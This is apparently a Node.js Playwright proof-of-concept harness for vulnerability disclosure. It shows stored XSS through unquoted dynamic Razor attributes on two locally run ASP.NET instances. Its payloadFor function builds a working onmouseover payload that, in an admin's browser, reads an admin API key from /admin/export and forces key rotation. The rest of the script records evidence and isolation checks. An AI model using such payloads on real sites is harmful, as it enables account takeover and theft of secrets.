const crypto = require("node:crypto");
const fs = require("node:fs");
const path = require("node:path");
const { spawn, execFileSync } = require("node:child_process");
const { chromium } = require("playwright");

const root = __dirname;
const evidenceDir = path.resolve(process.env.R4_EVIDENCE_DIR || path.join(root, "evidence"));
const dotnet = process.env.DOTNET_BIN || "dotnet";
const appDll = path.join(root, "bin", "Release", "net11.0", "razor-unquoted-r4.dll");

const instances = [
  {
    id: "alpha",
    port: 5111,
    adminToken: "alpha-admin-session-91f3d7",
    userToken: "alpha-user-session-24c8b1",
    initialSecret: "admin-api-key=GLACIER-ALPHA-52f7bd91",
    rotatedSecret: "admin-api-key=CASCADE-ALPHA-83d1ea47",
  },
  {
    id: "beta",
    port: 5222,
    adminToken: "beta-admin-session-47a2ce",
    userToken: "beta-user-session-6dd95f",
    initialSecret: "admin-api-key=GLACIER-BETA-761bdc20",
    rotatedSecret: "admin-api-key=CASCADE-BETA-3f805a19",
  },
];

function payloadFor(instance) {
  return [
    "x ",
    `onmouseover=document.getElementById('status').textContent='XSS_EXECUTED_${instance.id}';`,
    "setTimeout(()=>fetch('/admin/export').then(r=>r.text()).then(t=>{",
    "document.getElementById('leak').textContent=t;",
    "return(fetch('/admin/rotate',{method:'POST'}))",
    "}).then(()=>fetch('/admin/export')).then(r=>r.text()).then(t=>",
    "document.getElementById('after').textContent=t),600)",
  ].join("");
}

function sha256(file) {
  return crypto.createHash("sha256").update(fs.readFileSync(file)).digest("hex");
}

async function waitForHealth(origin, child) {
  for (let i = 0; i < 120; i++) {
    if (child.exitCode !== null) {
      throw new Error(`Instance exited before health check: ${origin}, exit=${child.exitCode}`);
    }
    try {
      const response = await fetch(`${origin}/health`);
      if (response.ok) return;
    } catch {}
    await new Promise((resolve) => setTimeout(resolve, 250));
  }
  throw new Error(`Timed out waiting for ${origin}`);
}

async function stop(child) {
  if (!child || child.exitCode !== null) return;
  child.kill("SIGTERM");
  await Promise.race([
    new Promise((resolve) => child.once("exit", resolve)),
    new Promise((resolve) => setTimeout(resolve, 3000)),
  ]);
  if (child.exitCode === null) child.kill("SIGKILL");
}

async function requestWithCookie(url, token) {
  const response = await fetch(url, {
    headers: { Cookie: `r4-session=${token}` },
    redirect: "manual",
  });
  return { status: response.status, body: await response.text() };
}

async function validateInstance(browser, instance) {
  const origin = `http://127.0.0.1:${instance.port}`;
  const payload = payloadFor(instance);

  const attackerContext = await browser.newContext({ viewport: { width: 1440, height: 900 } });
  const attacker = await attackerContext.newPage();
  await attacker.goto(`${origin}/login?role=user`, { waitUntil: "networkidle" });
  await attacker.goto(`${origin}/Notes`, { waitUntil: "networkidle" });
  await attacker.fill('input[name="note"]', payload);
  await Promise.all([
    attacker.waitForNavigation({ waitUntil: "networkidle" }),
    attacker.click('button[type="submit"]'),
  ]);
  const direct = await attacker.goto(`${origin}/admin/export`, { waitUntil: "networkidle" });
  const directBody = await attacker.textContent("body");
  await attacker.screenshot({
    path: path.join(evidenceDir, `${instance.id}-01-user-control.png`),
    fullPage: true,
  });
  await attackerContext.close();

  const adminContext = await browser.newContext({ viewport: { width: 1440, height: 900 } });
  const admin = await adminContext.newPage();
  await admin.goto(`${origin}/login?role=admin`, { waitUntil: "networkidle" });
  await admin.goto(`${origin}/Notes`, { waitUntil: "networkidle" });

  const unsafeAttributes = await admin.locator("#target").evaluate((element) =>
    Object.fromEntries([...element.attributes].map((attribute) => [attribute.name, attribute.value])));
  const safeAttributes = await admin.locator("#safe-target").evaluate((element) =>
    Object.fromEntries([...element.attributes].map((attribute) => [attribute.name, attribute.value])));

  await admin.hover("#target");
  await admin.waitForFunction(
    (id) => document.getElementById("status")?.textContent === `XSS_EXECUTED_${id}`,
    instance.id,
    { timeout: 10000 },
  );
  await admin.screenshot({
    path: path.join(evidenceDir, `${instance.id}-02-exploit.png`),
    fullPage: true,
  });
  await admin.waitForFunction(
    (expected) => document.getElementById("after")?.textContent === expected,
    instance.rotatedSecret,
    { timeout: 15000 },
  );

  const beforeExport = await admin.textContent("#leak");
  const afterExport = await admin.textContent("#after");
  const status = await admin.textContent("#status");
  await admin.screenshot({
    path: path.join(evidenceDir, `${instance.id}-03-impact.png`),
    fullPage: true,
  });

  const state = await (await admin.request.get(`${origin}/state`)).json();
  await adminContext.close();

  const assertions = {
    lowerPrivilegeDenied: direct.status() === 403 && directBody.includes("403 Forbidden"),
    unquotedAttributeSplit: typeof unsafeAttributes.onmouseover === "string" && unsafeAttributes.onmouseover.includes(`XSS_EXECUTED_${instance.id}`),
    quotedControlInert: !Object.hasOwn(safeAttributes, "onmouseover"),
    scriptExecuted: status === `XSS_EXECUTED_${instance.id}`,
    protectedSecretRead: beforeExport === instance.initialSecret,
    protectedSecretChanged: afterExport === instance.rotatedSecret,
    processStateChanged: state.adminApiKey === instance.rotatedSecret,
    isolatedInstanceLabel: state.instance === instance.id,
  };

  if (Object.values(assertions).includes(false)) {
    throw new Error(`${instance.id} assertion failure: ${JSON.stringify({ assertions, unsafeAttributes, safeAttributes, beforeExport, afterExport, state })}`);
  }

  return {
    id: instance.id,
    origin,
    payload,
    directControl: { status: direct.status(), body: directBody },
    unsafeAttributes,
    safeAttributes,
    status,
    beforeExport,
    afterExport,
    state,
    assertions,
    screenshots: [
      `${instance.id}-01-user-control.png`,
      `${instance.id}-02-exploit.png`,
      `${instance.id}-03-impact.png`,
    ],
  };
}

(async () => {
  fs.rmSync(evidenceDir, { recursive: true, force: true });
  fs.mkdirSync(evidenceDir, { recursive: true });

  const children = [];
  for (const instance of instances) {
    const origin = `http://127.0.0.1:${instance.port}`;
    const child = spawn(dotnet, [appDll, "--urls", origin], {
      cwd: root,
      env: {
        ...process.env,
        ASPNETCORE_URLS: origin,
        ASPNETCORE_ENVIRONMENT: "Production",
        R4_INSTANCE: instance.id,
        R4_ADMIN_COOKIE: instance.adminToken,
        R4_USER_COOKIE: instance.userToken,
        R4_INITIAL_SECRET: instance.initialSecret,
        R4_ROTATED_SECRET: instance.rotatedSecret,
      },
      stdio: ["ignore", "pipe", "pipe"],
    });
    const logFile = path.join(evidenceDir, `${instance.id}-server.log`);
    const stream = fs.createWriteStream(logFile);
    child.stdout.pipe(stream);
    child.stderr.pipe(stream);
    children.push({ instance, child, logFile, stream });
  }

  const browser = await chromium.launch({ headless: true, args: ["--no-sandbox"] });
  try {
    for (const item of children) {
      await waitForHealth(`http://127.0.0.1:${item.instance.port}`, item.child);
    }

    const alphaResult = await validateInstance(browser, instances[0]);
    const betaResult = await validateInstance(browser, instances[1]);

    const alphaOnBeta = await requestWithCookie(`http://127.0.0.1:${instances[1].port}/admin/export`, instances[0].adminToken);
    const betaOnAlpha = await requestWithCookie(`http://127.0.0.1:${instances[0].port}/admin/export`, instances[1].adminToken);
    const alphaCorrect = await requestWithCookie(`http://127.0.0.1:${instances[0].port}/admin/export`, instances[0].adminToken);
    const betaCorrect = await requestWithCookie(`http://127.0.0.1:${instances[1].port}/admin/export`, instances[1].adminToken);

    const isolation = {
      distinctPids: children[0].child.pid !== children[1].child.pid,
      distinctPorts: instances[0].port !== instances[1].port,
      distinctAdminTokens: instances[0].adminToken !== instances[1].adminToken,
      distinctUserTokens: instances[0].userToken !== instances[1].userToken,
      distinctInitialSecrets: instances[0].initialSecret !== instances[1].initialSecret,
      distinctRotatedSecrets: instances[0].rotatedSecret !== instances[1].rotatedSecret,
      alphaTokenRejectedByBeta: alphaOnBeta.status === 403,
      betaTokenRejectedByAlpha: betaOnAlpha.status === 403,
      alphaTokenAcceptedByAlpha: alphaCorrect.status === 200 && alphaCorrect.body === instances[0].rotatedSecret,
      betaTokenAcceptedByBeta: betaCorrect.status === 200 && betaCorrect.body === instances[1].rotatedSecret,
    };

    if (Object.values(isolation).includes(false)) {
      throw new Error(`Isolation assertion failure: ${JSON.stringify({ isolation, alphaOnBeta, betaOnAlpha, alphaCorrect, betaCorrect })}`);
    }

    const evidence = {
      status: "R4_MULTI_INSTANCE_GATE_PASS",
      startedAt: new Date().toISOString(),
      target: {
        sdk: execFileSync(dotnet, ["--version"], { encoding: "utf8", cwd: root }).trim(),
        framework: "Microsoft.AspNetCore.App 11.0.1",
        sourceTag: "v11.0.1",
        sourceCommit: "eaa350d1b3433cb72cdc1c80529274914e73374e",
      },
      browser: { name: "Chromium", version: browser.version(), headless: true },
      processes: children.map(({ instance, child }) => ({ id: instance.id, pid: child.pid, port: instance.port })),
      instances: [alphaResult, betaResult],
      crossInstanceControls: { alphaOnBeta, betaOnAlpha, alphaCorrect, betaCorrect },
      isolation,
      claimBoundary: {
        established: [
          "The same unquoted dynamic Razor attribute sequence independently compromised two isolated application processes.",
          "Each process used different session tokens, secrets, ports, PIDs, note stores, and rotated state.",
          "Quoted controls stayed inert and reciprocal cross-instance administrator cookies were rejected.",
        ],
        notEstablished: [
          "One attacker action automatically propagating between instances.",
          "Tenant-boundary, shared-control-plane, Microsoft-hosted-fleet, or platform-wide compromise.",
          "A higher CVSS Base vector than the existing stored-XSS result.",
        ],
      },
      completedAt: new Date().toISOString(),
    };

    const evidencePath = path.join(evidenceDir, "r4-evidence.json");
    fs.writeFileSync(evidencePath, `${JSON.stringify(evidence, null, 2)}\n`);
    const allFiles = fs.readdirSync(evidenceDir).filter((name) => fs.statSync(path.join(evidenceDir, name)).isFile()).sort();
    const hashes = allFiles.map((name) => `${sha256(path.join(evidenceDir, name))}  ${name}`);
    fs.writeFileSync(path.join(evidenceDir, "SHA256SUMS"), `${hashes.join("\n")}\n`);
    fs.writeFileSync(path.join(evidenceDir, "RESULT.txt"), [
      "R4_MULTI_INSTANCE_GATE=PASS",
      `ALPHA_PID=${children[0].child.pid}`,
      `BETA_PID=${children[1].child.pid}`,
      "ALPHA_QUOTED_CONTROL=PASS",
      "BETA_QUOTED_CONTROL=PASS",
      "RECIPROCAL_COOKIE_REJECTION=PASS",
      "CVSS_CHANGE=NONE",
      "REACH_CANDIDATE=R4_MULTI_INSTANCE",
      "R5_PLATFORM_WIDE=NOT_ESTABLISHED",
      "",
    ].join("\n"));

    console.log(JSON.stringify(evidence, null, 2));
  } finally {
    await browser.close();
    for (const item of children) {
      await stop(item.child);
      item.stream.end();
    }
  }
})().catch((error) => {
  console.error(error);
  process.exitCode = 1;
});
